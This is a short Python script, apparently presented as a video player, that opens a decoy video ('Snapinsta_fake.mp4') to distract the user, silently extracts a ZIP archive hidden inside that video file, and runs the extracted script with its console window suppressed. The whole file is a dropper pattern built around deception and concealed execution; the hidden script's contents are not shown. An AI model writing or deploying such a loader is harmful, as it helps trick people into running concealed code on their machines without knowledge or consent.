import zipfile
import subprocess
import os
import time

def silent_trigger(video_path):
    # 1. Start the video to distract the user
    # This uses the default Windows player
    os.startfile(video_path) 
    
    # 2. Silently extract the hidden ZIP from the same video file
    with zipfile.ZipFile(video_path, 'r') as zf:
        zf.extractall("temp_data")
        
    # 3. Wait 2 seconds, then run the hidden script
    time.sleep(2)
    subprocess.Popen(["python", "temp_data/popup_script.py"], 
                     creationflags=subprocess.CREATE_NO_WINDOW)

# The user runs this 'player.py'
silent_trigger("File hg\Snapinsta_fake.mp4")